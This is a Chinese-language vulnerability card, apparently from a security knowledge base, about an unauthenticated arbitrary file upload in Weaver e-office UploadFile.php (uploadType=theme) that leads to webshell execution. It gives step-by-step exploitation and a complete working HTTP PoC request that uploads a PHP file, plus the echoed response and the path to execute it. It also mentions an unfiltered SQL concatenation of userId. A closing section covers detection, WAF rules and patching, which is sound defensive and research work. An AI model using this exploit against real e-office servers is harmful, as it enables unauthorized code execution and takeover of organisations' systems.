---
id: web-generic-file-upload-weaver-eoffice-theme-arbitrary-upload-md5-filename
title: 泛微 e-office UploadFile.php 前台 theme 分支缺扩展名白名单：任意文件以 md5 文件名落 images/themes 并解析 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: weaver-eoffice-uploadfile-theme-arbitrary-upload
aliases:
- 泛微 e-office theme 分支任意文件上传
- UploadFile.php uploadPicture theme
- images/themes 上传 getshell
- eoffice uploadType theme 未授权上传
tags:
- php
- file-upload
- arbitrary-file-upload
- webshell
- rce
- weaver
- eoffice
- unauth
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V859
  verified_at: '2026-11-16T12:41:08+08:00'
  notes: 已对照原文10094全文与23图核对：theme 分支无扩展名白名单，=md5(time()). 落 images/themes/，成功响应 json_encode name 回显；PoC 响应与截图 img/20（268243e3ca5f886aef6b199e1926a2bd.php、unlink themes// Permission denied）完全一致。与既有 eoffice_logo 卡为同一 UploadFile.php uploadPicture 的不同 uploadType 分支（目录 images/themes vs images/logo、文件名 md5 vs 固定 logo-eoffice、需读响应取文件名 vs 固定路径），非重复，保留双卡。注意既有 logo 卡正文称『theme 分支有白名单』为错误表述（10069 原文未展示 theme 分支代码），建议其 verifier 修正。版本：原文称漏洞涉及版本未深究，未标 affected_versions。
---

## 一句话结论

泛微 e-office 的 `/general/index/UploadFile.php?m=uploadPicture&uploadType=theme` 前台接口中，`theme` 分支未像同文件 `login_logo`/`login_bg` 分支那样校验扩展名白名单，直接把上传文件以 `md5(time())` + 原扩展名落盘到 web 根目录 `images/themes/`；成功响应 JSON 回显该文件名，未登录攻击者据回显访问 `images/themes/<md5>.php` 即可执行任意 PHP 代码，未授权 getshell。

## 原理

- **入口**：`UploadFile.php` 先 `include_once "inc/conn.php"`，再 `$upload->{$_GET['m']}($connection)` 按 `m` 动态调用方法；`uploadPicture()` 从 `$_REQUEST['uploadType']` 取分支类型，`theme` 分支对应的上传目标目录是 `$_SERVER['DOCUMENT_ROOT'] . "/images/themes/"`。
- **缺白名单**：同文件 `login_logo` 分支有 `in_array(strtolower($ext), array(".jpg", ".jpeg", ".png", ".gif"))` 白名单，`login_bg` 分支还配合 `createThumb()` 做图片处理；`theme` 分支只有 `$ext = $this->getFileExtension($_FILES['Filedata']['name'])`（取文件名最后一个点之后的部分），随后 `$_targetFile = md5(time()) . $ext`、`move_uploaded_file($tempFile, $targetFile)` 直接落盘，扩展名原样保留，`.php` 可执行。
- **文件名回显**：落盘文件名是 `md5(time())`，攻击者无法直接预测；但成功分支执行 `echo json_encode(array("name" => $_targetFile, "width" => ..., "height" => ...))`，把最终文件名回显到响应里，攻击者从响应 JSON 取出 `name` 再访问即可。
- **成立前提**：`general/index/UploadFile.php` 前台可达、无需登录；`images/themes/` 位于 web 根下且代码会自动 `mkdir`；Apache/PHP 对 `.php` 后缀按脚本解析。
- **旁路细节**：`userId` 取自 GET 并直接拼接进 `SELECT * FROM user WHERE USER_ID='{$userId}'` 与 `UPDATE user ...`，不做过滤；传入数字 userId（如 `userId=1`）可让流程走到成功分支。即使 user 表无匹配行，`$themeImage` 为空导致 `unlink(images/themes//)` 告警、`getimagesize()` 对 PHP 文件返回 false，上传与 `name` 回显仍会发生（这两处只是告警/字段为空，不影响 getshell）。

## 触发条件

- 目标为存在该 `UploadFile.php` 的泛微 e-office 版本（文章测试环境为 e-office v9.0，Windows + Apache 2.0.47 + PHP 5.2.5；文章未给出精确受影响版本区间）。
- `/general/index/UploadFile.php` 前台可直接访问，接口无认证。
- `images/themes/` 目录可写（不存在时代码自动创建），且该目录下文件按脚本解析。
- 上传表单字段名必须为 `Filedata`。

## 利用步骤

1. 确认 `POST /general/index/UploadFile.php?m=uploadPicture&uploadType=theme&userId=1` 可达。
2. multipart 上传文件字段 `Filedata`，filename 为 `test.php`，内容为 PHP 代码。
3. 读取响应 JSON 中的 `name` 字段（形如 `268243e3ca5f886aef6b199e1926a2bd.php`）；响应体前面可能有 `unlink(...)` 的 Warning，不影响。
4. 请求 `http://target/images/themes/<name>`，PHP 代码执行。

## PoC

最小请求（成功响应示例）：

```
POST /general/index/UploadFile.php?m=uploadPicture&uploadType=theme&userId=1 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="Filedata"; filename="test.php"
Content-Type: image/jpeg

<?php phpinfo();?>
------x--
```

响应：

```
<br /><b>Warning</b>:  unlink(C:/eoffice/webroot/images/themes//) [function.unlink]: Permission denied ... 
{"name":"268243e3ca5f886aef6b199e1926a2bd.php","width":null,"height":null}
```

随后访问 `http://target/images/themes/268243e3ca5f886aef6b199e1926a2bd.php` 得到 phpinfo 页面，证明命令/PHP 执行成功。

## 变体与关联

- 同一接口 `eoffice_logo` 分支也缺白名单（固定文件名 `logo-eoffice.<ext>`），见 [[web-generic-file-upload-weaver-eoffice-uploadfile-logo-arbitrary-file-upload]]；两者是同一文件的不同 uploadType 分支、各自独立缺失校验，补丁对两个分支都补了同一段扩展名白名单，并给 `userId`/`$targetFile` 等拼接点套了 `SecurityFilter()`。
- `login_logo`、`login_bg` 分支有扩展名白名单，不能直接上传 PHP；`login_bg` 还对缩略图目录做了 12 个文件上限并调用 `createThumb()` 做图片处理，属于有校验分支。
- `userId` 被直接拼接进 SQL，存在 SQL 注入面，但文章未给出该方向的完整利用，本卡不展开。
- 审计同类产品时可按 uploadType 分支逐一比对「是否共用同一个扩展名白名单」，此类分支间校验不一致是常见未授权上传来源。

## 检测与防御

- 升级官方补丁包；无法升级时在 WAF/网关拦截 `general/index/UploadFile.php` 的 `m=uploadPicture` 外部请求，或限制 `uploadType` 只允许业务实际使用的值。
- 修复：所有上传分支统一走扩展名白名单 + 内容检测，落盘名强制随机且不带用户可控扩展名；`images/` 下目录禁止脚本解析（`php_admin_flag engine off` 或等效配置）。
- 检测：访问日志中 `UploadFile.php?m=uploadPicture&uploadType=theme` 的 POST，随后同一 IP 访问 `/images/themes/<32位hex>.php`；响应 JSON 含 `"name":"<32hex>.php"` 特征；巡检 `images/themes/`、`images/logo/` 下的非图片扩展名文件。
